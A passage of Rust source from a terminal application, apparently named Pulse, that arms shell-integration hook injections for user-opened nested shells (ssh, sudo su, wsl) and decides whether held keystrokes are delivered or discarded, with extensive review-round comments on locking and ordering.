pub(crate) fn with_undelivered_for(note: &str, n: usize, why: &str) -> String {
    let mark = |s: &str| s.contains("typed during setup w");
    let rest: Vec<&str> = note.split(" · ").filter(|p| !p.is_empty() && !mark(p)).collect();
    let mut out = rest.join(" · ");
    if !out.is_empty() {
        out.push_str(" · ");
    }
    out.push_str(&undelivered_note_for(n, why));
    out
}

impl Core {
    /// R12 (Opus A N4): say what was not delivered for terminal `id`, on its
    /// status line (the existing hover note — `PersistStatus.note`). Must be
    /// called with NO writer, map or upload lock held (it takes `state`).
    pub(super) fn flush_undelivered_notice(&self, id: Uuid) {
        // R13 (Neon 1 F5): first, what was decided under a writer and runs
        // only now (its status line comes before the undelivered count,
        // which joins it).
        let after = AFTER_WRITER.lock().remove(&id).unwrap_or_default();
        for what in after {
            match what {
                AfterWriter::GuardFailed { removed, why } => self.inband_guard_failed_after(id, removed, &why),
                AfterWriter::Abandoned { removed } => self.inband_abandoned_after(id, removed),
            }
        }
        // Nothing recorded: nothing to publish (every pump tick asks — no
        // slot is taken for it).
        if !UNDELIVERED.lock().contains_key(&id) {
            return;
        }
        // R14 (Astra 14, Neon R13-2 / F1): one structured event per
        // episode recorded since the last flush — its delta what THIS flush
        // discarded, its total the episode's so far (the hover note says
        // the total: R13 replaced the count, so it shrank and a repeated
        // count was no news). R15 (Astra 11): and per REASON.
        //
        // R15 (Astra 11): serial allocation AND publication (the status
        // and its snapshot broadcast) in ONE hold of the terminal's
        // publication slot: events are published in serial order, each in
        // a snapshot of its own — a newer episode never publishes first and
        // so suppresses an older one (R14 allocated, released, then
        // published).
        //
        // R16 (Astra 13): what was recorded is DRAINED inside that hold too,
        // so a new runtime's install (`discard_reset_status`, which takes
        // the same slot) is ordered against it as a whole: an event
        // recorded before the install is published before the install
        // clears it, and one recorded after belongs to the new runtime —
        // R15 drained first, and a flush paused between its drain (or its
        // allocation) and its publication put the old runtime's event into
        // the new one's status. Logged once the slot is released (Neon 2
        // N15-5: the file logger never runs under it).
        let slot = pub_slot(id);
        #[cfg(test)]
        {
            super::testpoint::hit_for("discard-publish-enter", id);
            if slot.is_locked() {
                super::testpoint::hit_for("discard-publish-waits", id);
            }
        }
        let mut last = slot.lock();
        let Some(pending) = UNDELIVERED.lock().remove(&id) else { return };
        let said = self.publish_discards_locked(id, &mut last, pending);
        drop(last);
        for line in said {
            emit_log(log::Level::Info, line);
        }
    }

    /// R16 (Astra 13): publish `pending` (in order, each in a snapshot of
    /// its own) in terminal `id`'s publication slot, held by the caller
    /// (`last`). Returns the log lines, for the caller to write once the
    /// slot is released.
    fn publish_discards_locked(&self, id: Uuid, last: &mut Option<PublishedDiscard>, pending: Vec<PendingDiscard>) -> Vec<String> {
        let mut said = Vec::new();
        for p in pending {
            let (rec, ev) = next_discard(*last, p, Instant::now());
            *last = Some(rec);
            #[cfg(test)]
            super::testpoint::hit_for("discard-allocated", id);
            said.push(format!(
                "terminal {id}: {} typed keystroke(s) were not delivered ({}; episode {}, {} so far) — said on the tab's status line",
                ev.delta, ev.reason, ev.episode, ev.total
            ));
            // (Belt and braces: in serial order, an older event is never
            // published over a newer one.)
            self.persist_status(id, |s| {
                if s.discard.as_ref().is_none_or(|d| d.serial < ev.serial) {
                    s.note = with_undelivered_for(&s.note, ev.total as usize, &ev.reason);
                    s.discard = Some(ev);
                }
            });
            #[cfg(test)]
            super::testpoint::hit_for("discard-published", id);
        }
        said
    }

    /// R16 (Astra 13): a NEW held runtime's status (`persist_installed_
    /// status`): `f` applied, and the discard event cleared, in terminal
    /// `id`'s publication slot — never between another flush's allocation
    /// and its publication. What was recorded before it is published first
    /// (said, then cleared with its runtime: never lost, never carried into
    /// the new one). Called with no lock held.
    pub(super) fn discard_reset_status(&self, id: Uuid, f: impl FnOnce(&mut crate::state::PersistStatus)) {
        let slot = pub_slot(id);
        #[cfg(test)]
        if slot.is_locked() {
            super::testpoint::hit_for("discard-reset-waits", id);
        }
        let mut last = slot.lock();
        let pending = UNDELIVERED.lock().remove(&id);
        let said = pending.map(|p| self.publish_discards_locked(id, &mut last, p)).unwrap_or_default();
        if let Some(p) = last.as_mut() {
            // Cleared below: nothing of it is left to age out.
            p.live = false;
        }
        self.persist_status(id, |s| {
            f(s);
            s.discard = None;
        });
        drop(last);
        for line in said {
            emit_log(log::Level::Info, line);
        }
    }

    /// R14 (Opus A low): the hover note's undelivered segment, and the
    /// discard event with it, age out after `DISCARD_TTL` (R13's never
    /// did: a tab that once dropped type-ahead said so indefinitely).
    /// Shared upkeep of the io tick. R15: each in its terminal's
    /// publication slot (never between a newer event's allocation and its
    /// publication); no other lock is held.
    ///
    /// R16 (Astra lock table): a slot another terminal's publication holds
    /// is skipped, never waited for — the shared io tick (every lane's
    /// injections and timers behind it) is not stalled by one terminal's
    /// publication; that terminal's note ages out on a later tick.
    pub(super) fn expire_discards(&self, now: Instant) {
        let slots: Vec<(Uuid, PubSlot)> = PUBLISHED.lock().iter().map(|(id, s)| (*id, s.clone())).collect();
        for (id, slot) in slots {
            let Some(mut last) = slot.try_lock() else { continue };
            let Some(p) = last.as_mut().filter(|p| p.live && now.saturating_duration_since(p.at) >= DISCARD_TTL) else { continue };
            // (Only a terminal of THIS core — the slots are process-wide:
            // one core never retires another's note unseen, as test cores
            // running side by side would.)
            if self.state.lock().terminal(id).is_none() {
                continue;
            }
            p.live = false;
            let serial = p.serial;
            self.persist_status(id, |s| {
                // Only the event that aged (a newer one keeps its note).
                if s.discard.as_ref().is_some_and(|d| d.serial == serial) {
                    s.discard = None;
                    s.note = super::persist::note_reason(&s.note);
                }
            });
            drop(last);
        }
    }

    /// TEST ONLY (R14): terminal `id`'s published discard is `by` older.
    #[cfg(test)]
    pub(super) fn test_age_discard(&self, id: Uuid, by: Duration) {
        if let Some(p) = pub_slot(id).lock().as_mut() {
            if let Some(at) = p.at.checked_sub(by) {
                p.at = at;
            }
        }
    }

    /// Arm an injection for a WITNESSED nested-shell episode. The single
    /// call site is `open_nested_chain`, which fires only from a
    /// token-checked exec hook classified by `tracker::nested_shell_cmd` —
    /// so an injection can never be armed for a shell Pulse did not watch
    /// being opened.
    pub(super) fn arm_nesthook(&self, id: Uuid, opener: &str) {
        // R12 (Astra 4): the episode's first look at its processes is taken
        // HERE, at the opener's sighting, whatever the injection's verdict —
        // every evidence taker later reads that one binding.
        self.episode_census(id, opener);
        // R13 (Astra 9): a reader whose write failed part-way may still be
        // parked in its reads: no new token is registered (a deeper one
        // would read as that reader's endpoint closing) and nothing typed.
        if self.nesthook_quarantined(id) {
            ninfo!("terminal {id}: nested hook injection skipped — an earlier injection's reader may still be parked in its reads (its write failed part-way)");
            return;
        }
        // typed-ssh-nested: the episode marker is read BEFORE the state lock
        // (`hook_fed_family_ids` orders them this way; one order, no
        // deadlock).
        let episode_live = self.nested_open.lock().contains(&id);
        let (hooked, opt_in, claude_kind, posix_world) = {
            let state = self.state.lock();
            let Some(t) = state.terminal(id) else { return };
            let fam = crate::state::shell_family(&t.kind, &t.program, &t.args);
            // typed-ssh-nested: what has to be POSIX is the world the nested
            // shell RUNS IN, not the shell that typed the opener. Three ways
            // to be there:
            //   1. a hook-fed FAMILY (WSL/ssh) is already there;
            //   2. this very opener CROSSES (`ssh <host>`, `wsl`,
            //      `docker exec -it ... bash`) — one step, even from pwsh;
            //   3. a crossing episode is ALREADY live, so a plain `sudo su`
            //      typed inside it is depth 2 in a POSIX world (the
            //      `ssh host` → `sudo su` shape).
            let posix_world = matches!(
                fam,
                crate::state::ShellFamily::WslShell { .. }
                    | crate::state::ShellFamily::Ssh { .. }
            ) || crate::daemon::tracker::crosses_to_posix(opener)
                || (episode_live
                    && t.nested_chain.as_ref().is_some_and(|c| {
                        c.cmds
                            .first()
                            .is_some_and(|o| crate::daemon::tracker::crosses_to_posix(o))
                    }));
            (
                t.hooked,
                t.shell_cfg.clone().unwrap_or_default().auto_reestablish,
                matches!(t.kind, TermKind::Claude { .. }),
                posix_world,
            )
        };
        // The token is minted and REGISTERED before a byte is typed: the
        // injected shell's very first hook (its `init`) must already be
        // acceptable, or it would be logged as a spoof and the shell would
        // silently degrade — the exact failure mode this feature must never
        // have.
        let token = bootstrap::mint_token();
        let depth = {
            // R13 (Astra lock table): logged after the global `blocks` map
            // is released (declared before it: dropped after it).
            let _defer = LogDefer::new();
            let mut map = self.blocks.lock();
            let Some(store) = map.get_mut(&id) else { return };
            let already = store.nested_depth();
            match arm_verdict(hooked, posix_world, opt_in, claude_kind, already) {
                ArmVerdict::Arm => {}
                why => {
                    // WrongFamily is the pwsh/cmd common case — debug, not a
                    // warning about something the user should act on.
                    emit_log(log::Level::Debug, format!("terminal {id}: nested hook injection skipped ({why:?}) for {}", opener.trim()));
                    return;
                }
            }
            match store.push_nested_token(token.clone()) {
                Some(d) => d,
                None => {
                    ninfo!("terminal {id}: nested hook injection skipped (token cap reached)");
                    return;
                }
            }
        };
        // remote-persistence: the new token goes into a held session's
        // checkpoint BEFORE it is typed — a power cut right after the shell
        // got it must not leave a checkpoint that rejects its hooks. J5: if
        // that write failed, the token is NOT typed (its shell could not be
        // recognized after a restart): it is withdrawn and the injection
        // stands down.
        if self.persist_held_spawn(id) && !self.persist_sync_held(id) {
            if let Some(s) = self.blocks.lock().get_mut(&id) {
                s.pop_nested_below(depth - 1);
            }
            // K3: the checkpoint's desired identity is rolled back too (it
            // took the withdrawn token before the write failed): re-synced
            // from the store without it — whether or not THIS write lands,
            // no later save or capture records a token never typed.
            self.persist_sync_held(id);
            log::warn!("terminal {id}: nested hook injection skipped — the held session's checkpoint could not be written");
            return;
        }
        let len = self
            .journal(id)
            .map(|j| j.lock().absolute_len())
            .unwrap_or(0);
        let now = Instant::now();
        let inj = bootstrap::nested_injection(&token);
        debug_assert!(inj.within_line_limit(), "injected line exceeds the canonical-mode cap");
        let mut e = NestHook::new(depth, inj, opener.trim(), len, now);
        e.token = token.clone();
        e.evidence = self.injection_evidence(id, depth, opener);
        // A previous entry is superseded; anything it was holding for the
        // user goes to the shell it was typed for (M1: on the ownership
        // verdict — otherwise discarded).
        if !self.install_nesthook(id, e) {
            return;
        }
        log::info!(
            "terminal {id}: nested hook injection armed (depth {depth}, opener {}) — waiting for the nested prompt to settle",
            opener.trim()
        );
    }

    /// remote-persistence Phase 2: arm a SECOND payload for the nested shell
    /// at `depth` — the session-holder promotion — through the very same
    /// pump (prompt-shaped row, echo wait, erase, held input, honest aborts).
    /// No token is minted: the promoted shell keeps the token the hooks
    /// were injected under, so the depth-`depth` registration stays valid.
    pub(super) fn arm_nesthook_with(
        &self,
        id: Uuid,
        depth: usize,
        inj: bootstrap::NestedInjection,
        opener: &str,
        guard: Option<String>,
    ) -> bool {
        self.arm_nesthook_tagged(id, depth, inj, opener, guard, None)
    }

    /// `arm_nesthook_with`, for a step of the in-band upload `upload` (its
    /// token): a stand-down or a failed guard of THIS payload ends that
    /// upload, never a later one.
    pub(super) fn arm_nesthook_tagged(
        &self,
        id: Uuid,
        depth: usize,
        inj: bootstrap::NestedInjection,
        opener: &str,
        guard: Option<String>,
        upload: Option<(String, super::persist::UpStep)>,
    ) -> bool {
        if !inj.within_line_limit() {
            log::warn!("terminal {id}: promotion payload exceeds the line limit — not armed");
            return false;
        }
        // The whole episode, captured NOW (the caller has just validated it).
        let guard = match guard {
            Some(token) => match self.payload_guard(id, depth, token, opener) {
                Some(g) => Some(g),
                None => {
                    log::info!("terminal {id}: late payload not armed — its episode is not identifiable");
                    return false;
                }
            },
            None => None,
        };
        let len = self.journal(id).map(|j| j.lock().absolute_len()).unwrap_or(0);
        let mut e = NestHook::new(depth, inj, opener.trim(), len, Instant::now());
        e.guard = guard;
        e.upload = upload;
        // R10-4: the REAL outcome (R10 returned true after giving up).
        if !self.install_nesthook(id, e) {
            return false;
        }
        log::info!("terminal {id}: nested payload armed (depth {depth}) — waiting for the nested prompt to settle");
        true
    }

    /// Install `e` as terminal `id`'s injection, superseding the one in
    /// flight (its held input goes where its ownership verdict says). R10:
    /// the slot must be EMPTY when `e` goes in — an entry armed by another
    /// thread between the removal and the insert is superseded in turn,
    /// never overwritten with its held bytes inside it.
    ///
    /// R10-4: returns whether `e` went in. R11 (Astra 6): an upload step
    /// goes in only while its upload is still waiting for exactly that step,
    /// of the spawn its guard was taken for — compared in the SAME map hold
    /// as the insert (lock order: nesthooks → the upload table, a leaf).
    /// It is checked BEFORE the injection in flight is superseded too: a
    /// stale step never removes (and releases the held input of) a
    /// successor's injection.
    fn install_nesthook(&self, id: Uuid, e: NestHook) -> bool {
        let current = |e: &NestHook| {
            e.upload
                .as_ref()
                .is_none_or(|(tok, step)| super::persist::inband_step_current(id, tok, *step, e.guard.as_ref().map(|g| g.gen)))
        };
        for _ in 0..8 {
            // R12 (Astra 5): the step's currency is judged in the SAME map
            // hold as the supersede's removal (R11 checked, then removed:
            // an upload that expired in between still had its successor's
            // injection removed).
            if !self.remove_nesthook_cond(id, None, None, &|| current(&e)) {
                log::info!("terminal {id}: an install step not armed — its upload ended or moved on");
                return false;
            }
            #[cfg(test)]
            super::testpoint::hit_for("install-vacated", id);
            let mut map = self.nesthooks.lock();
            // R13 (Astra 9): a reader whose lines were not all written may
            // still be parked in its reads: no payload is typed after it.
            if map.get(&id).is_some_and(|q| matches!(q.phase, Phase::Quarantined)) {
                drop(map);
                ninfo!("terminal {id}: nested injection not armed — an earlier injection's reader may still be parked in its reads (its write failed part-way)");
                return false;
            }
            if !current(&e) {
                drop(map);
                log::info!("terminal {id}: an install step not armed — its upload ended or moved on");
                return false;
            }
            if let std::collections::hash_map::Entry::Vacant(v) = map.entry(id) {
                v.insert(e);
                return true;
            }
        }
        // Eight concurrent re-arms in a row: let this one stand down.
        log::warn!("terminal {id}: nested injection not armed — the terminal kept re-arming another one");
        false
    }

    /// R10: the transport evidence an UNGUARDED injection for `opener`, at
    /// `depth`, can have. R11: a `Watched` one starts with nothing watched —
    /// the episode's own ssh is bound when the reader is due
    /// (`resolve_evidence`): at the opener's exec hook it may not run yet,
    /// and a background ssh would be taken for it.
    ///
    /// R11 (Neon 2 N10-4): the hops are THIS injection's (`injection_hops`):
    /// when the chain does not account for every depth, Unknown (R10 added
    /// the opener only if absent: `ssh dev` inside `ssh dev` read as ONE
    /// crossing, and hop #1's ssh vouched for hop #2).
    fn injection_evidence(&self, id: Uuid, depth: usize, opener: &str) -> Evidence {
        let Some(gen) = self.sessions.lock().get(&id).map(|s| s.gen) else {
            return Evidence::Unknown;
        };
        let (family, hops) = {
            let state = self.state.lock();
            let Some(t) = state.terminal(id) else { return Evidence::Unknown };
            let chain: Vec<String> = t.nested_chain.as_ref().map(|c| c.cmds.clone()).unwrap_or_default();
            (crate::state::shell_family(&t.kind, &t.program, &t.args), injection_hops(&chain, depth, opener))
        };
        let Some(hops) = hops else { return Evidence::Unknown };
        let hops: Vec<&str> = hops.iter().map(String::as_str).collect();
        match evidence_kind(&family, &hops) {
            EvidenceKind::Spawn => Evidence::Spawn(gen),
            // R14 (Neon 1 R13-3): with the typed lane off, no census binds
            // the hop's ssh — the tab's spawn is all the evidence there is,
            // and (like a Pulse ssh terminal's) it vouches only for a
            // shell that acknowledged its payload.
            EvidenceKind::Watched if !super::persist::typed_lane_on(id) => Evidence::Spawn(gen),
            EvidenceKind::Watched => Evidence::Watched(gen, Vec::new()),
            EvidenceKind::Unknown => Evidence::Unknown,
        }
    }

    /// R11 (Astra 4): bind a pending `Watched` injection's evidence to the
    /// episode's OWN ssh.exe (no lock held: a process-table walk). Found:
    /// watched. Not yet: still pending (no evidence). Ambiguous (another
    /// ssh.exe with the same arguments since the episode opened, or one
    /// that cannot be read): Unknown, for good.
    fn resolve_evidence(&self, id: Uuid, serial: u64) {
        let pending = self.nesthooks.lock().get(&id).is_some_and(|e| e.serial == serial && e.evidence.pending());
        if !pending {
            return;
        }
        let root = self.sessions.lock().get(&id).and_then(|s| s.root_pid);
        let Some((opener, since)) = self.state.lock().terminal(id).and_then(super::persist::episode_opener) else { return };
        let found = super::persist::episode_ssh_watch(id, root, &opener, since);
        let ambiguous = match self.nesthooks.lock().get_mut(&id).filter(|e| e.serial == serial && e.evidence.pending()) {
            Some(e) => match found {
                Some(w) => {
                    if let Evidence::Watched(_, cur) = &mut e.evidence {
                        *cur = w;
                    }
                    false
                }
                None => {
                    e.evidence = Evidence::Unknown;
                    true
                }
            },
            None => false,
        };
        // R13: said with the map released.
        if ambiguous {
            ninfo!("terminal {id}: the injection's ssh client is ambiguous — input held for it is never released");
        }
    }

    /// R12 (Astra 4): start the census of a pwsh/cmd tab's typed-ssh episode
    /// whose opener (`opener`, the chain's first command) was just sighted.
    /// Elsewhere (a WSL tab, a hook-fed family, a deeper hop) there is no
    /// Win32 ssh.exe of the hop's own to look for.
    fn episode_census(&self, id: Uuid, opener: &str) {
        let root = self.sessions.lock().get(&id).and_then(|s| s.root_pid);
        let found = {
            let state = self.state.lock();
            state.terminal(id).and_then(|t| {
                let win32 = matches!(
                    crate::state::shell_family(&t.kind, &t.program, &t.args),
                    crate::state::ShellFamily::Pwsh | crate::state::ShellFamily::Cmd
                );
                super::persist::episode_opener(t).filter(|(o, _)| win32 && o.trim() == opener.trim())
            })
        };
        if let Some((o, since)) = found {
            // R14 (Neon 1 R13-3): the census binds a typed ssh's OWN process
            // — evidence only the typed lane relies on (and whose open
            // issues are deferred with it). With the lane off it is never
            // started: a typed ssh's held input waits for its shell's
            // proven reader instead (`injection_evidence`, `held_owner`).
            if !super::persist::typed_lane_on(id) {
                return;
            }
            #[cfg(test)]
            super::testpoint::hit_for("episode-census", id);
            super::persist::episode_census_start(id, root, &o, since);
        }
    }

    /// TEST ONLY (R11): the production reader send of terminal `id`'s
    /// injection in flight, on the screen as it is now.
    #[cfg(test)]
    pub(super) fn test_send_reader(&self, id: Uuid) {
        let seen = self.journal_len(id).unwrap_or(0);
        let serial = self.nesthooks.lock().get(&id).map(|e| e.serial);
        if let Some(serial) = serial {
            self.send_nesthook_reader(id, serial, seen);
        }
    }

    /// TEST ONLY (R11): put a step-free injection (serial returned) in
    /// terminal `id`'s slot — another injection in flight.
    #[cfg(test)]
    pub(super) fn test_squat(&self, id: Uuid) -> u64 {
        let e = NestHook::new(1, bootstrap::nested_injection("SQ"), "sudo su", 0, Instant::now());
        let serial = e.serial;
        self.nesthooks.lock().insert(id, e);
        serial
    }

    /// TEST ONLY (R11): terminal `id`'s injection carries an upload step.
    #[cfg(test)]
    pub(super) fn test_injection_is_step(&self, id: Uuid) -> bool {
        self.nesthooks.lock().get(&id).is_some_and(|e| e.upload.is_some())
    }

    /// TEST ONLY (R11): the production evidence binding of terminal `id`'s
    /// injection in flight.
    #[cfg(test)]
    pub(super) fn test_resolve_evidence(&self, id: Uuid) {
        let serial = self.nesthooks.lock().get(&id).map(|e| e.serial);
        if let Some(serial) = serial {
            self.resolve_evidence(id, serial);
        }
    }

    /// TEST ONLY: a late payload (guarded) armed for terminal `id`.
    #[cfg(test)]
    pub(super) fn test_arm_guarded(&self, id: Uuid, gen: u64) {
        let mut e = NestHook::new(1, bootstrap::nested_injection_with("true"), "ssh u@h", 0, Instant::now());
        e.guard = Some(PayloadGuard { gen, ssh: Vec::new(), depth: 1, token: "T1".into(), opener: "ssh u@h".into(), key: String::new() });
        self.nesthooks.lock().insert(id, e);
    }

    /// TEST ONLY: a late payload (guard of spawn `guard_gen`) whose reader
    /// echo came back, holding `held` — then the payload write, under the
    /// writer, as the pump does it. Returns (written, entry left).
    #[cfg(test)]
    pub(super) fn test_payload_write(&self, id: Uuid, guard_gen: u64, held: &[u8]) -> (bool, bool) {
        let now = Instant::now();
        let mut e = NestHook::new(1, bootstrap::nested_injection_with("true"), "ssh u@h", 0, now);
        e.guard = Some(PayloadGuard { gen: guard_gen, ssh: Vec::new(), depth: 1, token: "T1".into(), opener: "ssh u@h".into(), key: String::new() });
        e.phase = Phase::AwaitEcho { sent: now, last_len: 0, last_change: now, rtt: None };
        e.held = held.to_vec();
        // A step of the upload in flight, if there is one (as `inband_inject_for` arms it).
        e.upload = super::persist::test_upload_step(id);
        self.nesthooks.lock().insert(id, e);
        let Some(writer) = self.sessions.lock().get(&id).map(|s| s.writer.clone()) else { return (false, false) };
        let mut w = writer.lock();
        let ok = self.write_nesthook_payload_locked(id, &mut **w, "test");
        drop(w);
        // (As every writer-holding path does once the writer is released:
        // R13 runs what was decided under it here.)
        self.flush_undelivered_notice(id);
        (ok, self.nesthooks.lock().contains_key(&id))
    }

    /// TEST ONLY: a late payload armed for the depth-1 shell carrying `T1` of
    /// the typed episode `opener` (its REAL guard, transport evidence
    /// included), its reader's echo back, holding `held` — then the
    /// production send path. Returns whether the payload was typed.
    #[cfg(test)]
    pub(super) fn test_send_guarded_payload(&self, id: Uuid, opener: &str, held: &[u8]) -> bool {
        let now = Instant::now();
        let Some(guard) = self.payload_guard(id, 1, "T1".into(), opener) else { return false };
        let mut e = NestHook::new(1, bootstrap::nested_injection_with("true"), opener, 0, now);
        e.guard = Some(guard);
        e.phase = Phase::AwaitEcho { sent: now, last_len: 0, last_change: now, rtt: None };
        e.held = held.to_vec();
        self.nesthooks.lock().insert(id, e);
        self.send_nesthook_payload(id, None, "test");
        self.nesthooks.lock().get(&id).is_some_and(|e| matches!(e.phase, Phase::AwaitInit { .. }))
    }

    /// TEST ONLY: the transport evidence of terminal `id`'s armed payload.
    #[cfg(test)]
    pub(super) fn test_payload_transport_dead(&self, id: Uuid) {
        if let Some(g) = self.nesthooks.lock().get_mut(&id).and_then(|e| e.guard.as_mut()) {
            g.ssh = vec![std::sync::Arc::new(super::procinfo::dead_watch())];
        }
    }

    /// K5: does the shell an injection's held input was typed for still own
    /// it? (Called under the terminal's writer, like every release.)
    fn held_input_owned(&self, id: Uuid, e: &NestHook) -> bool {
        // R12: an entry whose shell acknowledged its payload (`Hooked`)
        // releases on that acknowledgement; any other, elsewhere.
        // R13 (Astra 8): only an EXACT, LIVE acknowledgement of this
        // injection counts (`ack`) — not the phase another path may set.
        let at = if e.ack.is_some() { Release::Acknowledged } else { Release::Elsewhere };
        self.held_owner(id, &HeldOwner::of(e), at)
    }

    /// M1: THE ownership policy for held input, for every release path: the
    /// shell it was typed for is still registered at its depth WITH ITS OWN
    /// TOKEN (a replacement shell at that depth is not the owner), and for a
    /// guarded episode its transport is positively alive (no process
    /// evidence — WSL, MSYS ssh — is not ownership) and the episode current.
    /// Called under the terminal's writer, with no map lock held.
    ///
    /// N2: the shell must be the one IN FRONT — exactly at its depth (a
    /// deeper shell registered since is in front instead), the nested world
    /// still open — and its transport positively alive when there is
    /// process evidence of it (an unguarded injection's ssh.exe, captured at
    /// arm). R8 accepted the token at its slot alone: a registration proves
    /// neither that the shell took the token nor that it is still in front.
    ///
    /// R10: an unguarded injection's transport is judged by its `Evidence`
    /// — UNKNOWN never authorizes (R9 read an empty watch list as alive: an
    /// ssh.exe looked for before it started, a WSL ssh, a second hop).
    ///
    /// R11 (Astra 4): the evidence must vouch for the shell at the release
    /// point `at` (`Evidence::vouches`): a hop's own ssh anywhere; the spawn,
    /// or an enclosing hop's ssh, only right after the injection's own
    /// payload.
    fn held_owner(&self, id: Uuid, o: &HeldOwner, at: Release) -> bool {
        // R15 (Astra 2b): a terminal being deleted owns nothing.
        if o.token.is_empty() || o.depth == 0 || closing(id) {
            return false;
        }
        let in_front = self.blocks.lock().get(&id).is_some_and(|s| {
            let (_, nested) = s.tokens();
            nested.len() == o.depth && nested.get(o.depth - 1).is_some_and(|t| *t == o.token)
        });
        if !in_front || !self.nested_open.lock().contains(&id) {
            return false;
        }
        match &o.guard {
            Some(pg) => {
                Evidence::Watched(pg.gen, pg.ssh.clone()).vouches(Some(pg.gen), pg.depth, at) && self.payload_guard_check(id, pg).is_ok()
            }
            None => {
                // R14 (Neon 1 R13-3, Astra 4): with the typed lane OFF, a
                // typed ssh's own hop is no evidence of its own — its
                // binding comes from the census, which belongs to the
                // deferred lane. Its held input follows the same rule as
                // every other nested shell's: only the shell's proven
                // reader (its exact, live acknowledgement) releases it.
                if at != Release::Acknowledged && !super::persist::typed_lane_on(id) {
                    return false;
                }
                let gen_now = self.sessions.lock().get(&id).map(|s| s.gen);
                match &o.evidence {
                    // R16 (Opus A R15-1, the jump-host case): a transport
                    // Pulse cannot observe (a second hop inside a Pulse ssh
                    // terminal) vouches for NOTHING by itself — but once the
                    // injected shell's EXACT, LIVE acknowledgement came back
                    // (its own token, read from the spawn `acked_gen`), that
                    // and this verdict are the same evidence `Spawn` gives a
                    // `sudo su`: the shell is still registered in front at
                    // its depth with its token, the nested world open, and
                    // the spawn the acknowledgement was read from still the
                    // one running. A hop that dies afterwards hands the tty
                    // to the shell before it, whose prompt pops the token:
                    // the next line's verdict fails. R15 discarded this
                    // type-ahead even when the acknowledgement arrived.
                    Evidence::Unknown => at == Release::Acknowledged && gen_now.is_some() && o.acked_gen == gen_now,
                    ev => ev.vouches(gen_now, o.depth, at),
                }
            }
        }
    }

    /// R16 (Opus A R15-1): could the injected shell's exact, live
    /// acknowledgement (read from the spawn running now) release `o`'s held
    /// input — is it worth HOLDING until then? False only where no
    /// acknowledgement can: the shell's endpoint is already known closed
    /// (its token not in front, the world closed, the spawn replaced), a
    /// watched ssh is not proven alive, a guarded payload's episode is
    /// unproven. Called under the writer.
    fn ack_could_release(&self, id: Uuid, o: &HeldOwner) -> bool {
        let gen_now = self.sessions.lock().get(&id).map(|s| s.gen);
        let probe = HeldOwner { acked_gen: gen_now, ..o.clone() };
        self.held_owner(id, &probe, Release::Acknowledged)
    }

    /// R14 (Astra 4a): has the ingest processed what was read off terminal
    /// `id`'s PTY, so a shell's exit Pulse has already READ (its parent's
    /// prompt hook in the ingest's queue) is seen by the ownership verdict
    /// that follows?
    ///
    /// R15 (Opus A L2, Neon 1/2): judged on the spawn's WATERMARK
    /// (`IngestMarks`), not on `in_flight == 0` (which a sustained stream
    /// never shows: the release starved for `RELEASE_DRAIN_MAX` and was then
    /// discarded, its shell plainly in front). Reached when the ingest has
    /// processed everything read by NOW, or everything read by the verdict
    /// that last found it behind (`mark`, the reader's cumulative count
    /// then). Behind: `mark` is set (if it was not) and `Err(since)` says
    /// since when the piece waits. Reached clears `mark` (it is consumed by
    /// the piece it was taken for). No marks (no session, a spawn whose
    /// reader has not started or whose pipeline has ended): reached — the
    /// ownership verdict judges the rest.
    fn ingest_reached(&self, id: Uuid, mark: &mut Option<(u64, Instant)>) -> Result<(), Instant> {
        let gen = self.sessions.lock().get(&id).map(|s| s.gen);
        let marks = gen.and_then(|g| INGEST_MARKS.lock().get(&(id, g)).and_then(std::sync::Weak::upgrade));
        let Some(marks) = marks else {
            *mark = None;
            return Ok(());
        };
        let (read, done) = marks.now();
        if done >= read || mark.is_some_and(|(m, _)| done >= m) {
            *mark = None;
            return Ok(());
        }
        Err(mark.get_or_insert((read, Instant::now())).1)
    }

    /// R14 (Astra 4a): deliver input that waited for injection `serial`'s
    /// acknowledgement (`acked`: None when there was none; R15: its ingest
    /// watermark, see `ingest_reached`) — DELAYED
    /// input, written well after the reads that took the payload — under
    /// the writer `w`. It reaches only the shell that acknowledged, as
    /// established at the moment of each write; otherwise it is discarded
    /// (and said):
    ///   * no acknowledgement: nothing proves a reader — discarded;
    ///   * before EACH piece (one submitted line, or the unsubmitted tail)
    ///     the verdict is taken again: the ingest caught up with the PTY
    ///     (R15: up to its watermark, `ingest_reached`), so an exit already
    ///     read is seen — and then that shell still in front at its depth
    ///     with its token, the nested world open, its spawn the same
    ///     (`held_owner` at `Release::Acknowledged`). A write that BLOCKED
    ///     (backpressure) is followed by a fresh verdict: a shell that left
    ///     while it blocked never gets the next line;
    ///   * the ingest behind: `may_defer` keeps the rest for the next tick
    ///     (returned; `mark` is the watermark it waits for) — for at most
    ///     `RELEASE_DRAIN_MAX` after that mark was taken — else it is
    ///     discarded.
    ///
    /// R13 wrote the whole buffer on one verdict taken up to a pump tick
    /// after the acknowledgement, whatever the ingest had not yet read.
    ///
    /// THE ACCEPTED RESIDUAL (LEAD DECISION on Astra 1, R14): a write to a
    /// shared PTY cannot be bound to the process that will read it. A piece
    /// handed to the writer on a verdict that held is delivered to whatever
    /// reads the tty when the bytes get there: if the shell exits while that
    /// write is blocked (or its exit is still on the wire), that ONE piece —
    /// at most one submitted line — can reach its parent. Every later piece
    /// is judged again first, so after the parent's prompt is processed
    /// nothing more is delivered (pinned: r15_b2 `at_most_the_one_admitted_line`).
    /// The bytes are ordinary keystrokes the user typed for that shell,
    /// never a credential; v0.1.22 shipped the same held-release model.
    ///
    /// R16 (Astra 1a HIGH): "one submitted line" is SEMANTIC — a piece ends
    /// at a literal CR/LF or at a win32-input-mode Enter (`submission_end`,
    /// on the whole held buffer: every chunk held, in order). In that mode
    /// the GUI sends Enter as a key-down/up record pair and never a CR, so
    /// R15's CR/LF cut left every line typed that way in ONE piece — the one
    /// write could carry them all (pinned: r16_b2
    /// `the_one_admitted_line_holds_for_the_gui_encoder`). (A single Enter
    /// record with a repeat count above 1 is several submissions no cut can
    /// separate; no Pulse encoder emits one.)
    ///
    /// R16 (Opus A R15-2): the window the residual covers is "bytes the
    /// verdict has not seen", and the ingest WATERMARK widens it a little.
    /// `ingest_reached` accepts `done >= mark`, where `mark` is the reader's
    /// count when a verdict first found the ingest behind — up to one pump
    /// tick before this write (that reuse is what keeps a sustained stream
    /// from starving the release). Output read after the mark (a parent's
    /// prompt read in that tick, say) is not yet seen by the verdict, like
    /// output still on the wire. The bound is unchanged — at most the ONE
    /// piece admitted on that verdict; the next piece takes a fresh verdict
    /// after a fresh watermark — but the window is "read since the mark",
    /// not only "in transit". When the ingest keeps up (`done >= read` now,
    /// tried first) the mark is not used and the window is R14's.
    ///
